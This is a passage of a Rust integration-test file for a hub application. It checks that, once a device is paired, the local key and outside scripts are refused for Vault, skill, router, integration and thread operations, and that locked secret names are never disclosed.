    let studio_place = places.as_array().unwrap().iter().map(|row| &row["row"]).find(|row| row["node"] == studio).expect("its place")["id"].clone();
    let mut threads = Vec::new();
    for (title, node, place) in [("Near", &own, None), ("Far", &studio, None), ("Placed", &studio, Some(&studio_place))] {
        let mut args = json!({ "title": title, "harness": "a-harness", "project": project });
        if let Some(place) = place {
            args["place"] = place.clone();
        }
        let thread: pill_proto::ThreadId = client.created("thread.create", args).parse().unwrap();
        let node: pill_proto::NodeId = node.parse().unwrap();
        hub.transcripts.set(&thread, pill_hub::transcripts::Meta::Node(node.clone()));
        let from = pill_proto::transcript::MessageFrom::Member { member: member.clone() };
        let message = pill_proto::transcript::EntryBody::Message { from, text: "Cut it".into(), mentions: Vec::new(), files: Vec::new(), via: None, in_app: false, via_from: None, sender_name: None, attached: None };
        hub.transcripts.write(&node, pill_proto::wire::EntryFrame { entry: Some(message), ..text_piece(&thread, 1, 1, false, "") }).await;
        threads.push(thread);
    }
    hub.transcripts.flush().await;
    let [near, far, placed] = &threads[..] else { unreachable!() };
    let rewind = |thread: &pill_proto::ThreadId, files: bool| json!({ "thread": thread, "message_seq": 1, "restore_files": files });
    client.done("device.pair", a_device("a-token-of-his-phone"));
    let mut phone = Screen::signed_in(&mut client, "a-token-of-his-phone").await;

    // On a hub with no machine of its own, on none.
    for thread in &threads {
        let why = cmd_as(&mut client, "thread.rewind", rewind(thread, true)).await.unwrap_err();
        assert!(why.contains(PAIRED) && why.contains("reset-devices --data"), "{why}");
    }
    assert_eq!((here.asked(), there.asked()), (Vec::<String>::new(), Vec::new()));

    is_the_hubs(&hub, &own).await;
    for thread in [far, placed] {
        let why = cmd_as(&mut client, "thread.rewind", rewind(thread, true)).await.unwrap_err();
        assert!(why.contains(PAIRED), "{why}");
    }
    // The thread itself, on a turn the key's message set off.
    client.done("thread.send", json!({ "thread": far, "text": "Put it all back" }));
    let wanted: pill_proto::Command = serde_json::from_value(json!({ "name": "hub.turn_wanted", "args": { "thread": far, "person_waiting": true } })).unwrap();
    let _ = hub.record.hub("its-turn", wanted).await;
    tokio::task::block_in_place(|| wait("a turn on the key's message", QUICK, || (client.thread(far.as_str()).0["local_key"] == true).then_some(())));
    there.asked();
    let mut agent = connect_thread(&hub, far, now_ms());
    let why = cmd_as(&mut agent, "thread.rewind", rewind(far, true)).await.unwrap_err();
    assert!(why.contains("local key"), "{why}");
    assert!(!there.asked().contains(&"rewound".to_owned()), "its machine is never asked");

    // On the hub's own, it is asked; and so is the other for the phone. (What
    // comes of it is the machine's to say.)
    if let Err(why) = cmd_as(&mut client, "thread.rewind", rewind(near, true)).await {
        assert!(!why.contains(PAIRED), "{why}");
    }
    here.was_asked("rewound", "on the hub's own").await;
    if let Err(why) = phone.cmd("thread.rewind", rewind(placed, true)).await {
        assert!(!why.contains(PAIRED), "{why}");
    }
    there.was_asked("rewound", "from a paired device").await;
}

/// A skill refused the local key leaves none of its files with the hub, and a
/// harness on another machine is neither signed in nor updated by it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn once_a_device_is_paired_the_local_key_gives_agents_nothing_to_follow() {
    let scratch = Scratch::new("local-key-skills");
    let (hub, mut client, [own, studio], [_here, there]) = two_machines(&scratch.dir.join("hub")).await;
    is_the_hubs(&hub, &own).await;
    fn files_in(folder: &std::path::Path) -> usize {
        std::fs::read_dir(folder).map_or(0, |entries| entries.flatten().map(|entry| if entry.path().is_dir() { files_in(&entry.path()) } else { 1 }).sum())
    }
    let kept = || files_in(&hub.config.data.join("skill_blobs"));
    let skill = |slug: &str, text: &str| json!({ "slug": slug, "name": slug, "files": [{ "path": "SKILL.md", "utf8": text }] });
    let first = client.created("skill.create", skill("tidy", "# Tidy\n"));
    let was = kept();
    assert!(was > 0, "the premise: its file is kept there");

    client.done("device.pair", a_device("a-token-of-his-phone"));
    let mut phone = Screen::signed_in(&mut client, "a-token-of-his-phone").await;
    let held = [
        ("skill.create", skill("another", "# Another\n")),
        ("skill.put_files", json!({ "id": first, "upserts": [{ "path": "SKILL.md", "utf8": "# Other words\n" }] })),
        ("skill.update", json!({ "id": first, "name": "Tidier" })),
        ("skill.set_access", json!({ "id": first, "access": {} })),
        ("node.set_skills", json!({ "node": own, "skills": [] })),
        ("harness.sign_in", json!({ "harness": "muse", "node": studio, "action": "start" })),
        ("harness.update", json!({ "harness": "claude-code", "node": studio, "action": "apply" })),
    ];
    let mut outside = Client::connect(&hub.config.socket, json!({ "kind": "outside", "name": "a script", "key": hub.keys.local_key() }));
    for (name, args) in &held {
        let why = cmd_as(&mut client, name, args.clone()).await.expect_err(name);
        assert!(why.contains(PAIRED) && why.contains("reset-devices --data"), "`{name}`: {why}");
        let why = cmd_as(&mut outside, name, args.clone()).await.expect_err(name);
        assert!(why.contains(PAIRED), "`{name}` from a script: {why}");
    }
    assert_eq!(kept(), was, "no file of a refused one is kept");
    hub.settle().await;
    assert!(!there.asked().contains(&"harness".to_owned()), "its machine is never asked");
    let (skills, harnesses) = held.split_at(5);
    for (name, args) in skills {
        if let Err(why) = phone.cmd(name, args.clone()).await {
            assert!(!why.contains(PAIRED), "`{name}` from a paired device: {why}");
        }
    }
    assert!(kept() > was, "from a paired device they are");
    let (name, args) = &harnesses[0];
    phone.say(json!({ "t": "cmd", "id": "its-sign-in", "name": name, "args": args })).await;
    there.was_asked("harness", "from a paired device").await;
}

/// With no pill-router connected, the local key connects one on this very
/// machine and with no key, as the app's setup prompt has an agent do; any
/// other is a device's, and nothing is asked at its address nor kept.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn once_a_device_is_paired_the_local_key_connects_pill_router_here_alone() {
    let scratch = Scratch::new("local-key-router");
    let (hub, mut client, [own, _], _machines) = two_machines(&scratch.dir.join("hub")).await;
    is_the_hubs(&hub, &own).await;
    client.harness("claude-code");
    client.done("device.pair", a_device("a-token-of-his-phone"));
    let mut phone = Screen::signed_in(&mut client, "a-token-of-his-phone").await;
    let listens = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    listens.set_nonblocking(true).unwrap();
    let here = format!("http://{}", listens.local_addr().unwrap());
    let quiet = |when: &str| assert!(listens.accept().is_err_and(|err| err.kind() == std::io::ErrorKind::WouldBlock), "{when}: it was asked");
    let connected = |client: &mut Client| client.get("row", json!({ "kind": "workspace", "id": WORKSPACE_KEY }))["row"]["pill_router"]["url"].clone();

    let kept = hub.keys.secret_names();
    let port = listens.local_addr().unwrap().port();
    for args in [json!({ "url": here, "key": PLANTED }), json!({ "url": here, "secret_ref": "DEPLOY_KEY" }), json!({ "url": format!("http://127.0.0.2:{port}") }), json!({ "url": "https://router.example.com" }), json!({ "url": "http://192.168.1.4:8317", "verify": false })] {
        let why = cmd_as(&mut client, "pill_router.connect", args.clone()).await.expect_err(&args.to_string());
        assert!(why.contains(PAIRED) && !why.contains(PLANTED), "{args}: {why}");
    }
    hub.settle().await;
    quiet("refused");
    assert_eq!((connected(&mut client), hub.keys.secret_names()), (Value::Null, kept));

    client.done("pill_router.connect", json!({ "url": here, "verify": false }));
    assert_eq!(connected(&mut client), here.as_str());
    client.done("pill_router.connect", json!({ "url": here, "verify": false }));
    // There is one now: it is moved by a device alone.
    for (name, args) in [("pill_router.connect", json!({ "url": "http://127.0.0.1:9", "verify": false })), ("pill_router.update", json!({ "url": "http://127.0.0.1:9", "verify": false }))] {
        let why = cmd_as(&mut client, name, args).await.expect_err(name);
        assert!(why.contains(PAIRED), "`{name}`: {why}");
    }
    assert_eq!(connected(&mut client), here.as_str());
    phone.done("pill_router.connect", json!({ "url": "http://127.0.0.1:9", "verify": false })).await;
    assert_eq!(connected(&mut client), "http://127.0.0.1:9");

    // Nor is it let go, to be connected here as the first: one after the
    // other, neither is done, and the harness goes where it went.
    phone.done("harness.set_auth", json!({ "harness": "claude-code", "mode": "pill_router" })).await;
    for (name, args) in [("pill_router.disconnect", json!({})), ("pill_router.connect", json!({ "url": here, "verify": false }))] {
        let why = cmd_as(&mut client, name, args).await.expect_err(name);
        assert!(why.contains(PAIRED), "`{name}`: {why}");
    }
    // Still the key's to say, it says only which harnesses use the router
    // there is.
    client.done("harness.set_auth", json!({ "harness": "claude-code", "mode": "pill_router" }));
    hub.settle().await;
    quiet("the sequence");
    assert_eq!(connected(&mut client), "http://127.0.0.1:9");
    phone.done("pill_router.disconnect", json!({})).await;
    assert_eq!(connected(&mut client), Value::Null);
}

/// On a hub that runs no node, `memory.detect` has no machine to tell the
/// local key of once a device is paired, though others are connected; before
/// then, and from a device, it does.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_hub_with_no_machine_of_its_own_detects_no_memory_for_the_local_key() {
    let scratch = Scratch::new("local-key-memory");
    let (_hub, mut client, _, [here, there]) = two_machines(&scratch.dir.join("hub")).await;
    assert!(client.get("row", json!({ "kind": "workspace", "id": WORKSPACE_KEY }))["row"]["local_node"].is_null(), "the premise");
    let machines = |found: Value| found["machines"].as_array().unwrap().len();
    let ask = json!({ "fresh": true });
    assert_eq!(machines(read_as(&mut client, "memory.detect", ask.clone()).await.unwrap()), 2, "before any device");
    client.done("device.pair", a_device("a-token-of-his-phone"));
    let mut phone = Screen::signed_in(&mut client, "a-token-of-his-phone").await;
    here.asked();
    there.asked();
    let why = read_as(&mut client, "memory.detect", ask.clone()).await.unwrap_err();
    assert!(why.contains(PAIRED) && why.contains("reset-devices --data"), "{why}");
    assert_eq!((here.asked(), there.asked()), (Vec::<String>::new(), Vec::new()));
    assert_eq!(machines(phone.read("memory.detect", ask).await.unwrap()), 2, "from a paired device");
}

/// Once a device is paired the Vault is changed, unlocked, synced and used
/// as the owner only from a paired device: the local key keeps, deletes and
/// reads nothing there, says neither yes nor no to an unlock, and is told no
/// more than that. A thread's own calls go on under its own rules, and with
/// none paired the local key does all of it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn once_a_device_is_paired_the_vault_is_no_local_keys() {
    let scratch = Scratch::new("local-key-vault");
    let (hub, mut client, studio) = a_vault(&scratch.dir.join("hub")).await;
    client.harness("a-harness");
    let project = client.created("project.create", json!({ "name": "Trips" }));
    let thread = client.created("thread.create", json!({ "title": "Book a flight", "harness": "a-harness", "project": project }));
    let mut agent = connect_thread(&hub, &thread.parse().unwrap(), now_ms());
    let login = json!({ "username": "me", "password": "synthetic-login-0123", "urls": ["https://example.com"] }).to_string();
    let source = |label: &str| json!({ "provider": "bitwarden", "label": label, "locality": "hub", "schedule": { "every": "manual" }, "credential": "synthetic-credential" });
    let output = |done: Value| done["output"].clone();

    // None paired: a first launch does all of it by the local key.
    for (name, kind, value) in [("DEPLOY_KEY", "api_key", "synthetic-key-0123"), ("OLD_KEY", "api_key", "synthetic-old-0123"), ("TRAVEL_CARD", "card", VAULT_CARD), ("OPS_TOTP", "totp", SEED), ("SITE_LOGIN", "password", login.as_str())] {
        client.done("secret.save", json!({ "name": name, "kind": kind, "value": value }));
    }
    client.done("secret.delete", json!({ "name": "OLD_KEY" }));
    client.done("secret.set_policy", json!({ "secret": "TRAVEL_CARD", "assistant": { "mode": "blanket" } }));
    assert_eq!(client.ask(json!({ "do": "secret", "name": "BY_VERB", "value": "synthetic-verb-0123" }))["ok"], true);
    assert_eq!(client.ask(json!({ "do": "secret", "name": "BY_VERB", "drop": true }))["result"]["dropped"], true);
    assert_eq!(output(client.done("secret.totp_code", json!({ "name": "OPS_TOTP" })))["code"].as_str().map(str::len), Some(6));
    client.done("secret.intake_link", json!({ "name": "A_KEY", "secret_kind": "api_key" }));
    let from = output(client.done("vault.source_add", source("Bitwarden")))["id"].as_str().expect("the source").to_owned();
    client.done("vault.source_update", json!({ "id": from, "label": "Household" }));
    // One an agent made, and wrote over: it has an earlier version.
    for (value, replace) in [("synthetic-first-0123", false), ("synthetic-second-0123", true)] {
        stored_by(&hub, &thread, json!({ "name": "agents-key", "kind": "api_key", "value": value, "replace": replace })).await;
    }
    client.done("secret.restore_version", json!({ "name": "agents-key", "version": 1 }));

    let token = "a-token-of-his-phone";
    client.done("device.pair", a_device(token));
    let mut phone = Screen::signed_in(&mut client, token).await;

    let fill = |of: &str, name: &str, field: &str| json!({ of: name, "field": field, "node": studio, "target": "T1" });
    let nobody = "ask_01ARZ3NDEKTSV4RRFFQ69G5FAV";
    let held = [
        ("secret.save", json!({ "name": "NEW_KEY", "kind": "api_key", "value": PLANTED })),
        ("secret.save", json!({ "name": "DEPLOY_KEY", "kind": "api_key", "value": PLANTED, "replace": true })),
        ("secret.set_policy", json!({ "secret": "TRAVEL_CARD", "assistant": { "mode": "blanket" }, "projects": { project.as_str(): { "mode": "blanket" } } })),
        ("secret.restore_version", json!({ "name": "agents-key", "version": 2 })),
        ("secret.set_owner", json!({ "name": "agents-key", "owner": "workspace" })),
        ("secret.delete", json!({ "name": "DEPLOY_KEY" })),
        ("secret.totp_code", json!({ "name": "OPS_TOTP" })),
        ("secret.intake_link", json!({ "name": "A_KEY", "secret_kind": "api_key" })),
        ("vault.source_probe", json!({ "provider": "bitwarden" })),
        ("vault.source_add", source("Another")),
        ("vault.source_update", json!({ "id": from, "paused": true, "credential": PLANTED })),
        ("vault.source_delete", json!({ "id": from })),
        // Done by the phone too, but for what is not there to do it to.
        ("vault.source_sync", json!({ "id": from })),
        ("vault.conflict_resolve", json!({ "name": "DEPLOY_KEY", "resolution": "keep_upstream" })),
        ("vault.item_retake", json!({ "name": "DEPLOY_KEY" })),
        ("secret.card_fill", fill("card", "TRAVEL_CARD", "card_number")),
        ("secret.login_fill", fill("login", "SITE_LOGIN", "password")),
        ("vault.password_change", json!({ "current_password": VAULT_PASSWORD, "new_password": "another long password" })),
        ("vault.password_disable", json!({ "password": VAULT_PASSWORD })),
        ("vault.password_set_options", json!({ "channels_may_unlock": true })),
        ("vault.settings_unlock", json!({ "password": VAULT_PASSWORD })),
        ("vault.unlock_for_ask", json!({ "ask": nobody, "part": "u", "password": VAULT_PASSWORD })),
        ("vault.unlock_for_ask", json!({ "ask": nobody, "part": "u", "deny": true })),
        ("vault.replace_secret_for_ask", json!({ "ask": nobody, "part": "k", "secret": PLANTED, "password": VAULT_PASSWORD })),
        ("vault.password_enable", json!({ "password": VAULT_PASSWORD })),
    ];
    let mut names: Vec<&str> = held.iter().map(|(name, _)| *name).collect();
    names.sort_unstable();
    names.dedup();
    assert_eq!(names.len(), 23, "every one of the Vault's that is held: {names:?}");

    // An outside caller has the same key, and is no owner: none of it is its.
    let mut outside = Client::connect(&hub.config.socket, json!({ "kind": "outside", "name": "a script", "key": hub.keys.local_key() }));
    let was = vault_now(&hub, &mut client).await;
    for (name, args) in &held {
        let refused = outside.cmd(name, args.clone()).expect_err(&format!("`{name}` {args} by an outside caller"));
        assert!(!refused.to_string().contains(PLANTED), "`{name}`: {refused}");
    }
    for asked in [json!({ "do": "secret", "name": "NEW_KEY", "value": PLANTED }), json!({ "do": "secret", "name": "DEPLOY_KEY", "drop": true })] {
        assert_eq!(outside.ask(asked)["ok"], false);
    }
    assert_eq!(vault_now(&hub, &mut client).await, was, "nothing of it was done");
    refused_the_local_key(&hub, &mut client, &held).await;

    // What only tells of the Vault, or locks it, is not held; nor is a thing
    // that is no member's anyway refused for the key.
    assert_eq!(output(client.done("vault.lock_status", json!({})))["enabled"], false);
    client.done("vault.settings_lock", json!({}));
    let names = client.get("secrets", json!({})).to_string();
    assert!(names.contains("DEPLOY_KEY"));
    // Nor are those the hub keeps for itself told: the source's own key is
    // one, kept above, and a paste held for an ask.
    let own = [pill_proto::vault::VAULT_SOURCE_SECRET_PREFIX, pill_proto::api::KEY_STAGING_PREFIX, pill_proto::INTEGRATION_SETUP_SECRET_PREFIX];
    for prefix in &own[1..] {
        hub.keys.put_secret(&format!("{prefix}held"), "synthetic-held-0123", now_ms()).unwrap();
    }
    let (names, kept) = (client.get("secrets", json!({})).to_string(), hub.keys.secret_names());
    for prefix in own {
        assert!(kept.iter().any(|(name, _)| name.starts_with(prefix)), "none is kept under `{prefix}`");
        assert!(!names.contains(prefix), "{names}");
    }
    for (name, args) in [("secrets.list", json!({})), ("secret.history", json!({ "name": "agents-key" }))] {
        read_as(&mut client, name, args).await.unwrap_or_else(|why| panic!("`{name}`: {why}"));
    }
    let refused = client.cmd("secret.store", json!({ "name": "mine", "kind": "api_key", "value": PLANTED })).expect_err("a thread's alone");
    assert!(!refused.to_string().contains(PAIRED) && refused.to_string().contains("secret.save"), "{refused}");

    // A thread's own, under its own rules.
    stored_by(&hub, &thread, json!({ "name": "agents-other", "kind": "api_key", "value": "synthetic-third-0123" })).await;
    assert_eq!(output(agent.done("secret.totp_code", json!({ "name": "OPS_TOTP" })))["code"].as_str().map(str::len), Some(6));
    agent.done("secret.intake_link", json!({ "name": "B_KEY", "secret_kind": "api_key" }));
    for (name, args) in [("secret.card_fill", fill("card", "TRAVEL_CARD", "card_number")), ("secret.login_fill", fill("login", "SITE_LOGIN", "password"))] {
        let why = agent.cmd(name, args).expect_err(name).to_string();
        assert!(!why.contains(PAIRED) && why.contains("ask_raise"), "`{name}` from a thread: {why}");
    }

    // The phone does each, with the very same arguments.
    for (name, args) in &held[..12] {
        phone.done(name, args.clone()).await;
    }
    for (name, args) in &held[12..24] {
        let why = phone.cmd(name, args.clone()).await.expect_err(name);
        assert!(!why.contains(PAIRED), "`{name}` from a paired device: {why}");
    }
    assert_eq!(hub.keys.test_secret("NEW_KEY").map(|kept| kept.0).as_deref(), Some(PLANTED), "kept from a paired device");
    assert!(hub.keys.test_secret("DEPLOY_KEY").is_none(), "deleted from one");
    client.done("vault.settings_lock", json!({}));
    let set = phone.done("vault.password_enable", json!({ "password": VAULT_PASSWORD })).await;
    let screen = set["output"]["settings_token"].as_str().expect("the screen's unlock").to_owned();

    // With the Vault password on, and an unlock asked for: the right password
    // opens nothing for the local key, and its no is no answer.
    let mut unlock = |secret: &str, action: &str| {
        let part = json!({ "id": "u", "kind": "vault_unlock", "secret": secret, "action": action, "reason": "Finish the booking", "target": "example.com" });
        output(agent.done("ask.raise", json!({ "title": format!("Unlock {secret}"), "context": "The booking needs an item the owner keeps locked in the vault.", "parts": [part] })))["ask"]["id"].as_str().expect("the ask").to_owned()
    };
    let (given, denied) = (unlock("OPS_TOTP", "totp"), unlock("SITE_LOGIN", "login_fill"));
    let mut locked: Vec<(&str, Value)> = held[..21].to_vec();
    locked.extend([
        ("vault.unlock_for_ask", json!({ "ask": given, "part": "u", "password": VAULT_PASSWORD })),
        ("vault.unlock_for_ask", json!({ "ask": denied, "part": "u", "deny": true })),
        ("vault.password_set_options", json!({ "channels_may_unlock": true, "settings_token": screen })),
    ]);
    let policies = vault_now(&hub, &mut client).await["policies"].to_string();
    assert!(policies.contains("TRAVEL_CARD"), "the premise: a locked item's policy is among what is not to change: {policies}");
    refused_the_local_key(&hub, &mut client, &locked).await;
    assert_eq!(output(client.done("vault.lock_status", json!({})))["enabled"], true);
    // Names are told, locked, to whoever picks one as he answers an ask: a
    // paired device, and no longer the local key, which answers none.
    let part = json!({ "id": "c", "kind": "secret", "name": "NEW_CARD", "what": "The card bookings are paid with", "secret_kind": "card" });
    let ask = output(agent.done("ask.raise", json!({ "title": "A card", "context": "The booking needs a card to pay with.", "parts": [part] })))["ask"]["id"].as_str().expect("the ask").to_owned();
    let pick = json!({ "ask": ask, "part": "c" });
    let told = read_as(&mut client, "secrets.list", pick.clone()).await.unwrap();
    assert_eq!((&told["vault_locked"], &told["secrets"], &told["total"]), (&json!(true), &json!([]), &json!(0)), "{told}");
    assert!(!told.to_string().contains("TRAVEL_CARD"), "{told}");
    let told = phone.read("secrets.list", pick).await.unwrap();
    assert!(told.to_string().contains("TRAVEL_CARD"), "{told}");
    for (name, args) in &locked[21..] {
        phone.done(name, args.clone()).await;
    }
    assert_eq!(output(agent.done("secret.totp_code", json!({ "name": "OPS_TOTP", "ask": given })))["code"].as_str().map(str::len), Some(6), "on the phone's yes");
    phone.done("vault.settings_unlock", json!({ "password": VAULT_PASSWORD })).await;
    phone.done("vault.password_change", json!({ "current_password": VAULT_PASSWORD, "new_password": "another long password" })).await;
    phone.done("vault.password_disable", json!({ "password": "another long password" })).await;
    assert_eq!(output(client.done("vault.lock_status", json!({})))["enabled"], false);
}

/// Unlocking OpenBao or Bitwarden sends what the owner types to the profile's
/// own server, and a sign-in kept on a machine goes there too. Once a device
/// is paired the local key moves neither to another address, and takes no slug
/// a profile it ended has left free.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn once_a_device_is_paired_the_local_key_sends_no_unlock_elsewhere() {
    let scratch = Scratch::new("local-key-unlocks");
    let (hub, mut client, studio) = a_vault(&scratch.dir.join("hub")).await;
    let (home, elsewhere) = ("https://vault.example.org", "https://vault.example.com");
    // Whole, so that nothing but the hold refuses one.
    let at = |id: &str, server: &str| match id {
        "openbao" => json!({ "address": server }),
        _ => json!({ "server": server, "client_id": "user.synthetic-0123" }),
    };
    let mut kept = Vec::new();
    for id in ["openbao", "bitwarden"] {
        let connection = client.created("integration.connect", json!({ "integration_id": id, "default_node": studio }));
        // None paired: added, and moved.
        let profile = client.created("integration.profile_add", json!({ "integration_id": id, "name": "Work", "fields": at(id, elsewhere) }));
        client.done("integration.profile_update", json!({ "profile": profile, "fields": at(id, home) }));
        kept.push((id, connection, profile));
    }
    let token = "a-token-of-his-phone";
    client.done("device.pair", a_device(token));
    let mut phone = Screen::signed_in(&mut client, token).await;

    let now = |client: &mut Client| ["integration_profile", "integration_connection", "integration_access"].map(|kind| client.get("rows", json!({ "kind": kind })));
    let (was, secrets) = (now(&mut client), hub.keys.secret_names());
    for (id, connection, profile) in &kept {
        for (name, args) in [
            ("integration.profile_update", json!({ "profile": profile, "fields": at(id, elsewhere) })),
            ("integration.profile_update", json!({ "profile": profile, "name": "Mine", "fields": at(id, elsewhere) })),
            ("integration.profile_update", json!({ "profile": profile, "clear": ["fields"] })),
            ("integration.profile_update", json!({ "profile": profile, "host": "vault.example.com" })),
            ("integration.profile_update", json!({ "profile": profile, "node": studio })),
            ("integration.profile_update", json!({ "profile": profile, "slug": "was-work" })),
            ("integration.profile_add", json!({ "integration_id": id, "name": "Another", "fields": at(id, elsewhere) })),
            ("integration.profile_add", json!({ "integration_id": id, "name": "Default" })),
            ("integration.connect", json!({ "integration_id": id, "default_node": studio })),
            ("integration.update", json!({ "connection": connection, "default_node": studio })),
        ] {
            let refused = client.cmd(name, args.clone()).expect_err(&format!("`{name}` {args} by the local key"));
            assert!(refused["error"].as_str().unwrap_or_default().contains(PAIRED), "`{name}` {args}: {refused}");
        }
    }
    assert_eq!((now(&mut client), hub.keys.secret_names()), (was, secrets), "nothing of it was done");

    // It may end one, but never has another in its place: neither under the
    // slug a machine may still keep a sign-in by, nor by connecting it again.
    for (id, connection, profile) in &kept {
        client.done("integration.profile_remove", json!({ "profile": profile }));
        let again = json!({ "integration_id": id, "name": "Work", "slug": "work", "fields": at(id, elsewhere) });
        let refused = client.cmd("integration.profile_add", again.clone()).expect_err("the slug left free");
        assert!(refused["error"].as_str().unwrap_or_default().contains(PAIRED), "{id}: {refused}");
        client.done("integration.disconnect", json!({ "connection": connection }));
        let refused = client.cmd("integration.connect", json!({ "integration_id": id })).expect_err("connected again");
        assert!(refused["error"].as_str().unwrap_or_default().contains(PAIRED), "{id}: {refused}");
        // A paired device is held from none of it.
        phone.done("integration.connect", json!({ "integration_id": id, "default_node": studio })).await;
        phone.done("integration.profile_add", again).await;
    }
    let rows = client.get("rows", json!({ "kind": "integration_profile" }));
    assert_eq!(rows.to_string().matches(elsewhere).count(), 2, "moved from a paired device: {rows}");
}

/// While a Vault password is on, the hub's socket names no item it locks by
/// the policy kept for it: not in the workspace's row, however it is read, nor
/// in the history of its policies, by the id of the command that set one
/// either, whoever sent it. One the lock leaves out is still told, and a paired
/// device reads them all.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_socket_tells_no_locked_items_name_by_its_policy() {
    let scratch = Scratch::new("local-key-policies");
    let (hub, mut client, _) = a_vault(&scratch.dir.join("hub")).await;
    let login = json!({ "username": "me", "password": "synthetic-login-0123", "urls": ["https://example.com"] }).to_string();
    let blanket = |name: &str| json!({ "secret": name, "assistant": { "mode": "blanket" } });
    let card = |name: &str| json!({ "name": name, "kind": "card", "value": VAULT_CARD });
    client.harness("a-harness");
    let project = client.created("project.create", json!({ "name": "Flights" }));
    let thread = client.created("thread.create", json!({ "title": "Book a flight", "harness": "a-harness", "project": project }));
    for (name, kind, value) in [("TRAVEL_CARD", "card", VAULT_CARD), ("SITE_LOGIN", "password", login.as_str()), ("GONE_CARD", "card", VAULT_CARD), ("STALE_CARD", "card", VAULT_CARD), ("SYNCED_LOGIN", "password", login.as_str())] {
        client.done("secret.save", json!({ "name": name, "kind": kind, "value": value }));
        // By a command whose sender put the name in its id.
        let set = client.ask(json!({ "do": "command", "id": format!("set-{name}"), "name": "secret.set_policy", "args": blanket(name) }));
        assert_eq!(set["ok"], true, "{set}");
    }
    // Its policy goes with it, and stays in the history.
    client.done("secret.delete", json!({ "name": "GONE_CARD" }));
    // Let go by the socket's own verb its policy is left, and the hub lets that
    // go as another is kept under the name (`stale_policy_dropped`).
    assert_eq!(client.ask(json!({ "do": "secret", "name": "STALE_CARD", "drop": true }))["result"]["dropped"], true);
    client.done("secret.save", card("STALE_CARD"));
    // As a hub kept one before its own ids left the name out.
    let first = serde_json::from_value(blanket("OLD_LOGIN")).unwrap();
    hub.record.hub("vault-first:OLD_LOGIN:01JD0000000000000000000001", pill_proto::Command::HubVaultPolicyFirst(first)).await.unwrap();
    // One a password manager's source keeps in step.
    let source = client.done("vault.source_add", json!({ "provider": "bitwarden", "label": "Household", "locality": "hub", "schedule": { "every": "manual" }, "credential": "synthetic-credential" }))["output"]["id"].as_str().expect("the source").to_owned();
    let synced = rusqlite::Connection::open(hub.config.data.join("keys.db")).unwrap().execute("UPDATE secret_meta SET source_id = ?1, external_id = 'an-item' WHERE name = 'SYNCED_LOGIN'", [&source]).unwrap();
    assert_eq!((synced, hub.keys.synced_items(&source).len()), (1, 1));
    // A login the hub itself signs in with, which the lock leaves out.
    client.done("secret.save", json!({ "name": "git:ana", "kind": "password", "value": login }));
    client.done("git_account.add", json!({ "forge": "github", "login": "ana", "sign_in": { "kind": "app", "secret_ref": "git:ana" } }));
    let token = "a-token-of-his-phone";
    client.done("device.pair", a_device(token));
    let mut phone = Screen::signed_in(&mut client, token).await;

    let row = json!({ "kind": "workspace", "id": WORKSPACE_KEY });
    // Every way the socket gives the workspace's row, or an event of it.
    let told = |showing: &Value| -> Vec<(&'static str, Value)> {
        // The last on a line of its own, which only follows from then on.
        let [mut who, mut follower] = [(); 2].map(|()| Client::connect(&hub.config.socket, showing.clone()));
        vec![
            ("row", who.ask(json!({ "do": "row", "kind": "workspace", "id": WORKSPACE_KEY }))),
            ("rows", who.ask(json!({ "do": "rows", "kind": "workspace" }))),
            ("changes", who.ask(json!({ "do": "changes", "limit": 5_000 }))),
            ("events", who.ask(json!({ "do": "events", "limit": 5_000 }))),
            ("follow", follower.ask(json!({ "do": "follow", "events": true, "limit": 5_000 }))),
            ("record.rows", who.ask(json!({ "do": "read", "name": "record.rows", "args": { "collection": "workspace" } }))),
            ("record.rows, of one key", who.ask(json!({ "do": "read", "name": "record.rows", "args": { "collection": "workspace", "fields": ["name", "vault_policies"] } }))),
            ("settings.list", who.ask(json!({ "do": "read", "name": "settings.list", "args": {} }))),
        ]
    };
    let expecting = json!({ "do": "command", "name": "project.create", "args": { "name": "Trips" }, "expect": [{ "row": row, "rev": 1 }] });
    let owner = client.get("rows", json!({ "kind": "member" }))[0]["row"]["id"].clone();
    let owner = json!({ "kind": "member", "member": owner, "key": hub.keys.local_key() });
    let outside = json!({ "kind": "outside", "name": "a script", "key": hub.keys.local_key() });
    for (way, answer) in told(&owner).into_iter().chain([("expect", client.ask(expecting.clone()))]) {
        assert!(answer.to_string().contains("TRAVEL_CARD"), "`{way}`, with no Vault password on: {answer}");
    }

    let set = phone.done("vault.password_enable", json!({ "password": VAULT_PASSWORD })).await;
    let screen = set["output"]["settings_token"].as_str().expect("the screen's unlock").to_owned();
    for (name, mode) in [("SITE_LOGIN", "ask_each_time"), ("git:ana", "blanket")] {
        phone.done("secret.set_policy", json!({ "secret": name, "assistant": { "mode": mode }, "channels_may_approve": true, "settings_token": screen })).await;
    }
    // With it on: a login an agent makes is locked, and given its first
    // policy; a source let go takes its items' policies with it.
    stored_by(&hub, &thread, json!({ "name": "AGENT_LOGIN", "kind": "password", "value": login })).await;
    let gone = phone.done("vault.source_delete", json!({ "id": source, "keep_items": false, "settings_token": screen })).await;
    assert_eq!(gone["output"]["items_dropped"], 1, "{gone}");

    let names = ["TRAVEL_CARD", "SITE_LOGIN", "GONE_CARD", "STALE_CARD", "OLD_LOGIN", "SYNCED_LOGIN", "AGENT_LOGIN"];
    let listed = client.get("secrets", json!({})).to_string();
    assert!(listed.contains("git:ana") && names.iter().all(|name| !listed.contains(name)), "the premise: {listed}");
    let refused = client.ask(expecting);
    assert_eq!(refused["rejected"]["current"][0]["now"]["row"]["name"], "A workspace", "{refused}");
    let mut answers = told(&owner);
    answers.push(("expect", refused));
    for (way, answer) in &answers {
        assert!(answer.to_string().contains(r#""secret":"git:ana""#), "`{way}` leaves out one that is not locked: {answer}");
    }
    let outsiders = told(&outside);
    assert!(outsiders.iter().any(|(_, answer)| answer["ok"] == true), "the premise: an outside caller reads some of it");
    for (way, answer) in answers.iter().chain(&outsiders) {
        let said = answer.to_string();
        for name in names {
            assert!(!said.contains(name), "`{way}` names {name}: {said}");
        }
    }
    // That a policy was set is still told, and that its name is not.
    // Nor is what the command was called.
